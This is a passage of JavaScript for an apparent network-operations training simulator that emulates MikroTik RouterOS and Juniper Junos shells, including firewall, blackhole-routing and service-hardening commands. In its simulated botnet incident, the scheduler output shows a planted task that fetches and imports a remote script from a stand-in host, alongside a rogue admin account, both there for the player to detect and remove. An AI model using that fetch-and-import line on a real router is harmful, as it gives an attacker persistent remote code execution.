    const val = (k) => { const m = new RegExp('(?:^|[\\s\\[])' + k + '=("[^"]*"|[^\\s\\]]+)').exec(joined); return m ? m[1].replace(/"/g, '') : null; };
    const botnet = state.incidents.find((i) => i.kind === 'router_botnet' && i.targetId === dev.id && i.status === 'open');
    const wan = l3(state, dev).find((n) => n.wan);
    if (menu === 'ip service') {
      if (isPrint) {
        env.lines(['Flags: X - DISABLED, I - INVALID', 'Columns: NAME, PORT, ADDRESS, CERTIFICATE, VRF, MAX-SESSIONS']);
        const rows = SEC.ROS_SERVICES.map((s, i) => [String(i), r.disabled.includes(s.name) ? 'X' : ' ', s.name, String(s.port), r.restricted[s.name] || '', '', 'main', '20']);
        return table(['#', ' ', 'NAME', 'PORT', 'ADDRESS', 'CERTIFICATE', 'VRF', 'MAX-SESSIONS'], rows, null, 1).forEach((l, k) => env.out(l, k && / X /.test(l.slice(0, 4)) ? 'dim' : null));
      }
      const pick = (txt) => {
        const names = String(txt || '').replace(/^numbers=/, '').split(',').filter(Boolean);
        const out = [];
        for (const n of names) {
          const s = /^\d+$/.test(n) ? SEC.ROS_SERVICES[+n] : SEC.ROS_SERVICES.find((x) => x.name === n);
          if (!s) { env.err('no such item'); return null; }
          out.push(s.name);
        }
        return out;
      };
      if (kw(cmd, ['disable']) === 'disable' || kw(cmd, ['enable']) === 'enable') {
        const list = pick(args[0]);
        if (!list) return null;
        const on = kw(cmd, ['enable']) === 'enable';
        r.disabled = on ? r.disabled.filter((n) => !list.includes(n)) : [...new Set(r.disabled.concat(list))];
        SEC.recheck(state, dev);
        return null;
      }
      if (kw(cmd, ['set']) === 'set') {
        const list = pick(args[0]);
        if (!list) return null;
        const addr = val('address'), dis = val('disabled');
        for (const n of list) {
          if (addr != null) { if (addr) r.restricted[n] = addr; else delete r.restricted[n]; }
          if (dis != null) r.disabled = /^(yes|true)$/.test(dis) ? [...new Set(r.disabled.concat(n))] : r.disabled.filter((x) => x !== n);
        }
        SEC.recheck(state, dev);
        return null;
      }
    }
    if (menu === 'ip firewall filter') {
      if (isPrint) {
        env.out('Flags: X - DISABLED, I - INVALID; D - DYNAMIC');
        if (!r.fwDropWan) return null;
        return env.lines([' 0    ;;; bloqueia a gerência pela internet', '      chain=input action=drop in-interface=' + (wan ? wan.iface : 'sfp-sfpplus1') + ' log=no log-prefix=""']);
      }
      if (kw(cmd, ['add']) === 'add') {
        const chain = val('chain'), action = val('action'), inIf = val('in-interface');
        if (!chain || !action) return env.err('failure: chain and action required');
        if (chain === 'input' && /^(drop|reject)$/.test(action) && wan && inIf === wan.iface) { r.fwDropWan = true; SEC.recheck(state, dev); }
        else if (chain === 'input' && /^(drop|reject)$/.test(action) && !inIf) return env.err('(recusado pelo NOC: input drop sem in-interface derrubaria a sua própria sessão de gerência)');
        else env.dim('(regra criada; sem efeito na gerência exposta: use chain=input action=drop in-interface=' + (wan ? wan.iface : '<porta WAN>') + ')');
        return null;
      }
      if (kw(cmd, ['remove']) === 'remove') { if (r.fwDropWan) { r.fwDropWan = false; SEC.recheck(state, dev); } return null; }
    }
    if (menu === 'ip route' && (kw(cmd, ['add']) === 'add' || kw(cmd, ['remove']) === 'remove')) {
      const dst = val('dst-address');
      const ip = dst ? dst.replace(/\/32$/, '') : null;
      if (kw(cmd, ['add']) === 'add') {
        if (!dst) return env.err('failure: dst-address required');
        if (!/\/32$/.test(dst)) return env.err('(simulador: só rotas blackhole /32 para RTBH são aceitas aqui)');
        if (!/\bblackhole\b/.test(joined) && val('type') !== 'blackhole') return env.err('(use: /ip route add dst-address=' + dst + ' blackhole)');
        if (!isEdge) return env.err('(este roteador não fala BGP com a operadora; o blackhole precisa sair do roteador de borda)');
        const res = SEC.addBlackhole(state, ip, 'router');
        if (!res.ok) return env.err('failure: ' + res.msg);
        return env.dim('(rota anunciada à operadora com a community 65535:666; o tráfego para ' + ip + ' passa a ser descartado lá)');
      }
      const target = ip || (state.security.blackholes[+args[0]] || {}).ip;
      if (!target) return env.err('no such item');
      const res = SEC.removeBlackhole(state, target);
      if (!res.ok) return env.err('no such item');
      return null;
    }
    if (menu === 'system scheduler') {
      if (isPrint) {
        env.out('Flags: X - DISABLED');
        if (botnet && !r.sched) env.lines([' 0   name="upd" start-time=startup interval=5m owner="system1" policy=ftp,reboot,read,write,policy,test,password,sniff,sensitive', '      on-event=/tool fetch url="http://198.51.100.77/u.rsc" dst-path=u.rsc; /import u.rsc'], 'err');
        return null;
      }
      if (kw(cmd, ['remove']) === 'remove') {
        if (!botnet || r.sched) return env.err('no such item');
        r.sched = true;
        SEC.tryCleanRouter(state, dev);
        return null;
      }
    }
    if (menu === 'user') {
      if (isPrint) {
        env.out('Columns: NAME, GROUP, LAST-LOGGED-IN');
        const rows = [['0', 'admin', 'full', 'hoje']];
        if (botnet && !r.user) rows.push(['1', 'system1', 'full', 'hoje (' + (wan ? '203.0.113.' + (40 + hash(dev.id) % 150) : '?') + ')']);
        return table(['#', 'NAME', 'GROUP', 'LAST-LOGGED-IN'], rows, null, 1).forEach((l, k) => env.out(l, /system1/.test(l) ? 'err' : k === 0 ? null : null));
      }
      if (kw(cmd, ['remove']) === 'remove') {
        const who = (args[0] || '').replace(/^numbers=/, '');
        if (who === 'admin' || who === '0') return env.err('failure: can not remove yourself');
        if (!botnet || r.user || (who !== 'system1' && who !== '1')) return env.err('no such item');
        r.user = true;
        SEC.tryCleanRouter(state, dev);
        return null;
      }
    }
    if (menu === 'tool' && kw(cmd, ['torch']) === 'torch') {
      const ifc = val('interface') || args[0];
      if (!ifc) return env.err('failure: interface required');
      const rows = [];
      for (const a of SEC.attacks(state)) {
        const m = SEC.mitigation(state, a);
        const V = DCT.data.security.vectors[a.vector];
        if (m.residualGbps <= 0) continue;
        rows.push([V.proto === 'UDP' ? '17 (udp)' : '6 (tcp)', String(V.sport || (1024 + hash(a.id) % 60000)), a.ip, String(V.dport || 0), fmtBps(m.residualGbps * 1e9), lpad(Math.round(a.pps * m.residualGbps / a.gbps), 9)]);
      }
      for (const c of state.contracts.slice(0, 5)) {
        const ip = SEC.contractIp(state, c);
        if (ip) rows.push(['6 (tcp)', '443', ip, String(40000 + hash(c.id) % 20000), fmtBps(c.req.mbps * 1e6 * 0.4), lpad(Math.round(c.req.mbps * 40), 9)]);
      }
      env.out('Columns: PROTOCOL, SRC-PORT, DST-ADDRESS, DST-PORT, RX, RX-PACKETS (interface=' + ifc + ')');
      return env.lines(table(['PROTOCOL', 'SRC-PORT', 'DST-ADDRESS', 'DST-PORT', 'RX', 'RX-PACKETS'], rows, null, 1));
    }
    return undefined;
  }
  const fmtBps = (bps) => (bps >= 1e9 ? (bps / 1e9).toFixed(1) + 'Gbps' : bps >= 1e6 ? (bps / 1e6).toFixed(1) + 'Mbps' : Math.round(bps / 1e3) + 'kbps');

  T.shells.routeros = {
    prompt(env) { return '[admin@' + env.dev.name + '] ' + (env.ctx.menu ? '/' + env.ctx.menu.replace(/ /g, '/') : '') + '> '; },
    banner(env) {
      env.lines(['', '  MMM      MMM       KKK                          TTTTTTTTTTT      KKK', '  MMMM    MMMM       KKK                          TTTTTTTTTTT      KKK', '  MMM MMMM MMM  III  KKK  KKK  RRRRRR     OOOOOO      TTT     III  KKK  KKK', '  MMM  MM  MMM  III  KKKKK     RRR  RRR  OOO  OOO     TTT     III  KKKKK', '  MMM      MMM  III  KKK KKK   RRRRRR    OOO  OOO     TTT     III  KKK KKK', '  MMM      MMM  III  KKK  KKK  RRR  RRR   OOOOOO      TTT     III  KKK  KKK', '', '  MikroTik RouterOS 7.16.1 (c) 1999-2024       https://www.mikrotik.com/', '', 'Press F1 for help', ''], 'dim');
    },
    help(env) {
      env.hl('MikroTik RouterOS 7 — ' + EQ[env.dev.model].name + '. Menus com "/", ".." volta um nível.');
      env.lines(['  /interface print · /interface disable ether5 · /interface enable ether5', '  /interface ethernet monitor ether5 · /ip address print · /ip route print', '  /ip neighbor print · /system resource print · /system health print', '  /log print · /ping 10.0.0.1 · /export · quit', '  Porta desativada por loop-protect: /interface disable <porta> e depois /interface enable <porta>.', '  Segurança: /ip service print · /ip service disable telnet,ftp,www,api,api-ssl,winbox', '    /ip firewall filter add chain=input in-interface=<WAN> action=drop · /tool torch interface=<WAN>', '    /ip route add dst-address=<IP>/32 blackhole (RTBH) · /ip route remove [find dst-address=<IP>/32]', '    /system scheduler print · /user print']);
    },
    exec(env, argv, line) {
      if (line.trim() === '/' ) { env.ctx.menu = ''; return; }
      if (['exit', 'quit', 'logout'].includes(argv[0]) && !argv[0].startsWith('/')) { env.pop(); return env.dim('interrupted\nConnection to ' + env.dev.name + ' closed.'); }
      if (argv[0] === 'help' || argv[0] === '?') return T.shells.routeros.help(env);
      const { menu, rest } = rosResolveMenu(env.ctx, argv);
      if (!rest.length && menu !== (env.ctx.menu || '')) { env.ctx.menu = menu; return; }
      if (!rest.length) return;
      return rosExec(env, menu, rest, line);
    },
    complete(env, parts) {
      const words = ['/interface', '/ip', '/system', '/log', '/ping', '/export', '/user', '/tool', 'print', 'enable', 'disable', 'monitor', 'address', 'route', 'neighbor', 'resource', 'health', 'identity', 'routerboard', 'ethernet', 'service', 'firewall', 'filter', 'scheduler', 'torch', 'blackhole', 'remove', 'add', 'quit'];
      if (parts.length >= 2 && /^(enable|disable|monitor)$/.test(parts[parts.length - 2])) return ifaces(env.dev).map((i) => i.name);
      return words;
    },
    ownPipes: true,
  };

  // =====================================================================
  //  Juniper Junos (MX204)
  // =====================================================================
  function junosTerse(env, only) {
    const { state, dev } = env;
    const rows = [];
    for (const i of ifaces(dev)) {
      if (only && i.name !== only) continue;
      const ps = T.portStatus(state, dev, i.name);
      const admin = ps.st === 'disabled' ? 'down' : 'up';
      const link = ps.st === 'connected' ? 'up' : 'down';
      rows.push([i.name, admin, link, '', '']);
      const w = l3(state, dev).find((n) => n.wan && n.iface === i.name);
      if (w) rows.push([i.name + '.0', admin, link, 'inet', w.ip + '/' + w.len]);
      else if (ps.peer) rows.push([i.name + '.0', admin, link, 'eth-switch', '']);
    }
    if (!only) {
      for (const n of l3(state, dev).filter((x) => !x.wan)) rows.push(['irb.' + (n.vid || 30), 'up', 'up', 'inet', n.ip + '/' + n.len]);
      rows.push(['lo0.0', 'up', 'up', 'inet', '10.255.255.1        --> 0/0']);
    }
    table(['Interface', 'Admin', 'Link', 'Proto', 'Local                 Remote'], rows, null, 1).forEach((l, k) => env.out(l, k === 0 ? 'b' : / down/.test(l) ? (/^\S+\s+down/.test(l) ? 'warn' : 'err') : null));
  }
  function junosOp(env, argv, line) {
    const { state, dev } = env;
    const w = kw(argv[0], ['show', 'configure', 'ping', 'traceroute', 'exit', 'quit', 'help', 'request', 'clear', 'monitor', 'file', 'set']);
    if (w === '?') return env.err('error: ambiguous command');
    if (w === 'exit' || w === 'quit') { env.pop(); return env.dim('Connection to ' + dev.name + ' closed.'); }
    if (w === 'help') return T.shells.junos.help(env);
    if (w === 'configure') {
      env.ctx.mode = 'config';
      env.ctx.cand = Object.assign({}, env.ctx.cand || {});
      env.out('Entering configuration mode');
      return env.out('');
    }
    if (w === 'ping') {
      const host = argv[1];
      if (!host) return env.err('error: syntax error, expecting <host>');
      const r = T.resolve(state, host);
      const res = T.reach(state, env.snap, r);
      env.out('PING ' + host + ' (' + (r ? r.ip : host) + '): 56 data bytes');
      if (res.ok) for (let i = 0; i < 5; i++) env.out('64 bytes from ' + (r ? r.ip : host) + ': icmp_seq=' + i + ' ttl=64 time=' + (0.4 + (hash(host + i) % 300) / 1000).toFixed(3) + ' ms');
      else env.err('Request timeout for icmp_seq 0');
      return env.out('\n--- ' + host + ' ping statistics ---\n5 packets transmitted, ' + (res.ok ? 5 : 0) + ' packets received, ' + (res.ok ? 0 : 100) + '% packet loss');
    }
    if (w === 'traceroute') return argv[1] ? T.traceroute(env, argv[1]) : env.err('error: syntax error');
    if (w === 'request') return env.err('error: command bloqueado neste NOC (equipamento em produção)');
    if (w === 'set' || w === 'clear' || w === 'monitor' || w === 'file') return env.err("error: unknown command: '" + argv[0] + "' (use \"configure\" para alterar a configuração)");
    if (w !== 'show') return env.err("error: unknown command: '" + argv[0] + "'");
    const a = argv.slice(1).map((x) => x.toLowerCase());
    const s = kw(a[0], ['version', 'interfaces', 'chassis', 'lldp', 'route', 'bgp', 'log', 'system', 'configuration', 'arp']);
    if (!s || s === '?') return env.err("error: syntax error: " + (a[0] || '') );
    if (s === 'version') return env.lines(['Hostname: ' + dev.name, 'Model: mx204', 'Junos: 23.4R2-S2.1', 'JUNOS OS Kernel 64-bit  [20240805.1d6fbc2_builder_stable_13]', 'JUNOS OS runtime [20240805.1d6fbc2_builder_stable_13]', 'JUNOS Packet Forwarding Engine Support (MX/EX92XX Common) [23.4R2-S2.1]']);
    if (s === 'interfaces') {
      if (!a[1] || kw(a[1], ['terse']) === 'terse') return junosTerse(env);
      const ifc = ifaces(dev).find((i) => i.name === argv[2]);
      if (!ifc) return env.err('error: device ' + argv[2] + ' not found');
      if (kw(a[2] || '', ['terse']) === 'terse') return junosTerse(env, ifc.name);
      const ps = T.portStatus(state, dev, ifc.name);
      env.out('Physical interface: ' + ifc.name + ', ' + (ps.st === 'disabled' ? 'Administratively down' : 'Enabled') + ', Physical link is ' + (ps.st === 'connected' ? 'Up' : 'Down'), ps.st === 'connected' ? 'ok' : 'err');
      return env.lines(['  Interface index: ' + (148 + ifaces(dev).indexOf(ifc)) + ', SNMP ifIndex: ' + (501 + ifaces(dev).indexOf(ifc)), '  Description: ' + (peerLabel(state, ps) || ''), '  Link-level type: Ethernet, MTU: 9192, LAN-PHY mode, Speed: ' + speedTxt(ifc.mbps) + 'bps, BPDU Error: None, Loop Detect PDU Error: None', '  Device flags   : Present Running' + (ps.st === 'connected' ? '' : ' Down'), '  Interface flags: ' + (ps.st === 'disabled' ? 'Down ' : '') + 'SNMP-Traps Internal: 0x4000', '  Current address: ' + T.mac(dev.id + ifc.name, 'Juniper') + ', Hardware address: ' + T.mac(dev.id + ifc.name, 'Juniper'), '  Last flapped   : ' + T.isoTime(T.clock(dev.bootAt || 0, 300)) + ' BRT', '  Input rate     : ' + Math.round(((env.snap.net.cableLoad[ps.cable && ps.cable.id] || 0) * 0.3) * 1e6) + ' bps', '  Output rate    : ' + Math.round((env.snap.net.cableLoad[ps.cable && ps.cable.id] || 0) * 1e6) + ' bps']);
    }
    if (s === 'chassis') {
      const c2 = kw(a[1], ['hardware', 'environment', 'alarms']);
      const feeds = dev.feeds || dcim().feedsOf(dev);
      const tripped = dcim().trippedFeeds(state, dev.rackId);
      if (c2 === 'hardware') {
        const rows = [['Chassis', '', '', T.serial(dev), 'JNP204 [MX204]'], ['Midplane', 'REV 27', '750-069579', T.code('mp' + dev.id, 8), 'JNP204 [MX204] Midplane'], ['Routing Engine 0', 'BUILTIN', 'BUILTIN', '', 'RE-S-1600x8'], ['FPC 0', 'BUILTIN', 'BUILTIN', '', 'MPC-4XQSFP28-8XSFPP'], ['  PIC 0', 'BUILTIN', 'BUILTIN', '', '4XQSFP28 PIC'], ['  PIC 1', 'BUILTIN', 'BUILTIN', '', '8XSFPP PIC']];
        for (const i of ifaces(dev)) {
          const ps = T.portStatus(state, dev, i.name);
          if (!ps.cable && !ps.circuit) continue;
          rows.push(['    Xcvr ' + i.name.split('/').pop(), 'REV 01', '740-0' + (hash(i.name) % 90000 + 10000), T.code('x' + dev.id + i.name, 8), (i.mbps >= 100000 ? 'QSFP-100GBASE-' : 'SFP+-10G-') + (ps.cable && ps.cable.type === 'dac' ? 'CU1M' : 'SR')]);
        }
        feeds.forEach((f, k) => rows.push(['PEM ' + k, 'Rev 04', '740-069203', T.code('pem' + dev.id + k, 12), 'JPSU-650W-AC-AFO']));
        rows.push(['FPM 0', 'REV 06', '760-067749', T.code('fpm' + dev.id, 8), 'Front Panel Display']);
        for (let k = 0; k < 3; k++) rows.push(['Fan Tray ' + k, '', '', '', 'Fan Module, Airflow Out (AFO)']);
        return env.lines(['Hardware inventory:'].concat(table(['Item', 'Version', 'Part number', 'Serial number', 'Description'], rows, null, 2)));
      }
      if (c2 === 'environment') {
        const inlet = Math.round(env.snap.rackInlet[dev.rackId] || 22);
        const rows = feeds.map((f, k) => ['Power', 'PEM ' + k, tripped.includes(f) ? 'Check' : 'OK', '']);
        rows.push(['Temp', 'PEM 0', 'OK', (inlet + 13) + ' degrees C / ' + Math.round((inlet + 13) * 1.8 + 32) + ' degrees F'], ['', 'FPC 0 Intake Temp Sensor', 'OK', inlet + ' degrees C / ' + Math.round(inlet * 1.8 + 32) + ' degrees F'], ['', 'Routing Engine 0 CPU Temperature', 'OK', (inlet + 26) + ' degrees C / ' + Math.round((inlet + 26) * 1.8 + 32) + ' degrees F']);
        for (let k = 0; k < 3; k++) rows.push(['Fans', 'Fan Tray ' + k + ' Fan 0', 'OK', (7200 + inlet * 40) + ' RPM']);
        return table(['Class', 'Item', 'Status', 'Measurement'], rows, null, 2).forEach((l) => env.out(l, / Check/.test(l) ? 'err' : null));
      }
      if (c2 === 'alarms') {
        const al = feeds.map((f, k) => (tripped.includes(f) ? 'PEM ' + k + ' Input Failure' : null)).filter(Boolean);
        if (!al.length) return env.ok('No alarms currently active');
        env.err(al.length + ' alarms currently active');
        env.out('Alarm time               Class  Description');
        return al.forEach((x) => env.err(T.isoTime(env.now()) + ' BRT  Major  ' + x));
      }
      return env.err('error: syntax error, expecting <command>: hardware | environment | alarms');
    }
    if (s === 'lldp') {
      const nb = neighbors(state, dev);
      return env.lines(table(['Local Interface', 'Parent Interface', 'Chassis Id', 'Port info', 'System Name'], nb.map((n) => [n.local, '-', n.mac, n.port, n.sys]), null, 4));
    }
    if (s === 'route') {
      const nets = l3(state, dev);
      const wan = nets.find((n) => n.wan === 'primary' && T.portStatus(state, dev, n.iface).st === 'connected') || nets.find((n) => n.wan === 'redundant' && T.portStatus(state, dev, n.iface).st === 'connected');
      const live = nets.filter((n) => !n.wan || T.portStatus(state, dev, n.iface).st === 'connected');
      env.out('');
      env.out('inet.0: ' + (live.length * 2 + (wan ? 1 : 0)) + ' destinations, ' + (live.length * 2 + (wan ? 1 : 0)) + ' routes (' + (live.length * 2 + (wan ? 1 : 0)) + ' active, 0 holddown, 0 hidden)');
      env.out('+ = Active Route, - = Last Active, * = Both');
      env.out('');
      if (wan) env.lines(['0.0.0.0/0          *[BGP/170] ' + rosUptime(state, dev, 0) + ', localpref 100', '                      AS path: ' + wan.as + ' I, validation-state: unverified', '                    >  to ' + wan.nh + ' via ' + wan.iface + '.0']);
      else env.warn('(sem rota padrão: nenhum circuito da operadora está de pé)');
      for (const n of live) {
        const ifn = n.wan ? n.iface + '.0' : 'irb.' + (n.vid || 30);
        env.lines([pad(n.net, 18) + ' *[Direct/0] ' + rosUptime(state, dev, 0), '                    >  via ' + ifn, pad(n.ip + '/32', 18) + ' *[Local/0] ' + rosUptime(state, dev, 0), '                       Local via ' + ifn]);
      }
      return;
    }
    if (s === 'bgp') return bgpSummary(env, 'junos');
    if (s === 'log') {
      const lines = logLines(state, dev, 'junos');
      if (!lines.length) return env.dim('(sem mensagens)');
      return lines.forEach((x) => { const c = T.clock(x.h, x.s); env.out(T.sysTime(c) + '  ' + dev.name + ' ' + x.m, /DOWN|BAD/.test(x.m) ? 'warn' : null); });
    }
    if (s === 'system') {
      const c2 = kw(a[1], ['uptime', 'alarms']);
      if (c2 === 'uptime') { const c = env.now(); return env.lines(['Current time: ' + T.isoTime(c) + ' BRT', 'System booted: ' + T.isoTime(T.clock(dev.bootAt || 0, 120)) + ' BRT (' + rosUptime(state, dev, env.session.secs) + ' ago)', 'Last configured: ' + T.isoTime(c) + ' BRT by admin']); }
      if (c2 === 'alarms') return env.ok('No alarms currently active');
      return env.err('error: syntax error');
    }
    if (s === 'configuration') return junosConfigShow(env, argv.slice(2));
    if (s === 'arp') return env.lines(table(['MAC Address', 'Address', 'Name', 'Interface', 'Flags'], neighbors(state, dev).filter((n) => n.ip).map((n) => [n.mac, n.ip, n.ip, 'irb.' + (n.caps === 'O' ? 10 : 20), 'none']), null, 7));
  }
  function junosConfigShow(env, path) {
    const { state, dev } = env;
    const cand = env.ctx.cand || {};
    const disabled = (n) => (n in cand ? cand[n] : dcim().ifaceState(state, dev.id, n) === 'admin-down');
    const list = path[0] === 'interfaces' && path[1] ? ifaces(dev).filter((i) => i.name === path[1]) : ifaces(dev);
    if (path[0] === 'interfaces' && path[1] && !list.length) return env.err('error: interface ' + path[1] + ' not found');
    if (!path.length || path[0] === 'interfaces') {
      if (!path.length) env.out('interfaces {');
      for (const i of list) {
        const ps = T.portStatus(state, dev, i.name);
        const w = l3(state, dev).find((n) => n.wan && n.iface === i.name);
        if (!ps.peer && !ps.circuit && !disabled(i.name)) continue;
        const ind = path.length > 1 ? '' : '    ';
        if (path.length < 2) env.out(ind + i.name + ' {');
        if (disabled(i.name)) env.out(ind + '    disable;', 'warn');
        if (peerLabel(state, ps)) env.out(ind + '    description "' + peerLabel(state, ps) + '";');
        if (w) env.out(ind + '    unit 0 {\n' + ind + '        family inet {\n' + ind + '            address ' + w.ip + '/' + w.len + ';\n' + ind + '        }\n' + ind + '    }');
        if (path.length < 2) env.out(ind + '}');
      }
      if (!path.length) env.out('}');
    }
  }
  function junosConf(env, argv, line) {
    const { state, dev } = env;
    const ctx = env.ctx;
    ctx.cand = ctx.cand || {};
    const w = kw(argv[0], ['set', 'delete', 'commit', 'rollback', 'show', 'exit', 'quit', 'top', 'run', 'edit', 'up', 'help', 'status']);
    const edit = () => { env.out(''); env.out('[edit]'); };
    if (w === 'run') return junosOp(env, argv.slice(1), line.replace(/^\s*run\s+/, ''));
    if (w === 'help') { T.shells.junos.help(env); return; }
    if (w === 'show') {
      if (/\|\s*compare/.test(line)) {
        env.skipPipes = true;
        const ch = Object.keys(ctx.cand).filter((n) => ctx.cand[n] !== (dcim().ifaceState(state, dev.id, n) === 'admin-down'));
        if (!ch.length) { edit(); return; }
        env.out('[edit interfaces]');
        for (const n of ch) { env.out('  ' + n + ' {'); env.out((ctx.cand[n] ? '+' : '-') + '    disable;', ctx.cand[n] ? 'ok' : 'err'); env.out('  }'); }
        return edit();
      }
      junosConfigShow(env, argv.slice(1).filter((x) => x !== '|'));
      return edit();
    }
    if (w === 'set' || w === 'delete') {
      const p = argv.slice(1);
      if (kw(p[0], ['interfaces']) === 'interfaces' && p[1]) {
        const ifc = ifaces(dev).find((i) => i.name === p[1]);
        if (!ifc) return env.err("error: invalid interface name '" + p[1] + "'");
        if (p[2] === 'disable') { ctx.cand[ifc.name] = w === 'set'; return edit(); }
        if (p[2] === 'description' || p[2] === 'unit' || p[2] === 'mtu') return edit();
        return env.err('syntax error.');
      }
      // Segurança: aplicados no commit (RTBH por rota discard; J-Web e telnet fechados).
      const pj = p.join(' ');
      const rt = /^routing-options static route (\d+\.\d+\.\d+\.\d+)\/32( discard)?/.exec(pj);
      if (rt && (w === 'delete' || rt[2])) { ctx.sec = (ctx.sec || []).concat({ op: w === 'set' ? 'bh+' : 'bh-', ip: rt[1] }); return edit(); }
      const sv = /^system services (web-management|telnet)/.exec(pj);
      if (sv) { ctx.sec = (ctx.sec || []).concat({ op: w === 'set' ? 'svc+' : 'svc-', svc: sv[1] }); return edit(); }
      if (kw(p[0], ['system', 'protocols', 'routing-options', 'policy-options', 'firewall', 'vlans']) ) { env.dim('(aceito, mas sem efeito no simulador)'); return edit(); }
      return env.err('syntax error.');
    }
    if (w === 'commit') {
      const ch = Object.keys(ctx.cand).filter((n) => ctx.cand[n] !== (dcim().ifaceState(state, dev.id, n) === 'admin-down'));
      if (argv[1] && kw(argv[1], ['check']) === 'check') { env.ok('configuration check succeeds'); return edit(); }
      for (const n of ch) dcim().setAdmin(state, dev.id, n, !ctx.cand[n]);
      ctx.cand = {};
      for (const op of ctx.sec || []) {
        const SEC = DCT.sim.security;
        if (op.op === 'bh+' || op.op === 'bh-') {
          if (!SEC.edges(state).some((d) => d.id === dev.id)) { env.err('warning: este roteador não fala BGP com a operadora; a rota discard não sai como blackhole'); continue; }
          const r = op.op === 'bh+' ? SEC.addBlackhole(state, op.ip, 'router') : SEC.removeBlackhole(state, op.ip);
          if (!r.ok) env.err('warning: ' + r.msg);
        } else {
          const j = SEC.junos(state, dev);
          j[op.svc === 'telnet' ? 'telnet' : 'web'] = op.op === 'svc+';
          SEC.recheck(state, dev);
        }
      }
      ctx.sec = [];
      env.ok('commit complete');
      if (argv[1] && kw(argv[1], ['and-quit']) === 'and-quit') { ctx.mode = 'exec'; env.out('Exiting configuration mode'); return; }
      return edit();
    }
    if (w === 'rollback') { ctx.cand = {}; ctx.sec = []; env.out('load complete'); return edit(); }
    if (w === 'exit' || w === 'quit') {
      const ch = Object.keys(ctx.cand).filter((n) => ctx.cand[n] !== (dcim().ifaceState(state, dev.id, n) === 'admin-down'));
      if (ch.length) {
        env.out('The configuration has been changed but not committed');
        env.out('Exit with uncommitted changes? [yes,no] (yes) ');
        ctx.pending = (e2, ans) => {
          if (/^n/i.test(ans)) { e2.out(''); e2.out('[edit]'); return; }
          ctx.cand = {};
          ctx.mode = 'exec';
          e2.out('Exiting configuration mode');
        };
        return;
      }
      ctx.mode = 'exec';
      ctx.cand = {};
      return env.out('Exiting configuration mode');
    }
    if (w === 'top' || w === 'up' || w === 'edit' || w === 'status') return edit();
    return env.err("unknown command: '" + argv[0] + "'");
  }
  T.shells.junos = {
    prompt(env) { return 'admin@' + env.dev.name + (env.ctx.mode === 'config' ? '# ' : '> '); },
    banner(env) { env.lines(['--- JUNOS 23.4R2-S2.1 Kernel 64-bit  JNPR-12.1-20240805.1d6fbc2_buil', ''], 'dim'); },
    help(env) {
      env.hl('Juniper Junos — MX204. Configuração em duas etapas: altere e depois "commit".');
      env.lines(['  show interfaces terse · show interfaces <porta> · show chassis hardware | environment | alarms', '  show lldp neighbors · show route · show bgp summary · show log messages · show system uptime', '  configure → set interfaces <porta> disable / delete interfaces <porta> disable → show | compare → commit → exit', '  rollback 0 descarta alterações não commitadas · "run <cmd>" executa comandos operacionais no modo configure', '  Segurança: delete system services web-management · delete system services telnet · set routing-options static route <IP>/32 discard (RTBH)', '  Pipes: | match X · | except X · | count · | last N · | no-more']);
    },
    exec(env, argv, line) {
      if (env.ctx.mode === 'config') return junosConf(env, argv, line);
      return junosOp(env, argv, line);
    },
    complete(env, parts) {
      const conf = env.ctx.mode === 'config';
      if (parts.length <= 1) return conf ? ['set', 'delete', 'commit', 'rollback', 'show', 'exit', 'run'] : ['show', 'configure', 'ping', 'traceroute', 'exit'];
      if (parts[0] === 'show' && parts.length === 2) return conf ? ['interfaces', '|'] : ['interfaces', 'chassis', 'lldp', 'route', 'bgp', 'log', 'system', 'version', 'configuration'];
      if (parts[0] === 'show' && parts[1] === 'chassis') return ['hardware', 'environment', 'alarms'];
      if ((parts[0] === 'set' || parts[0] === 'delete') && parts.length === 2) return ['interfaces'];
      if ((parts[0] === 'set' || parts[0] === 'delete') && parts.length === 4) return ['disable'];
      if (parts.includes('interfaces')) return ifaces(env.dev).map((i) => i.name).concat(['terse']);
      return [];
    },
  };

  T.netos = { findIface, longName, l3, neighbors, logLines };
})();
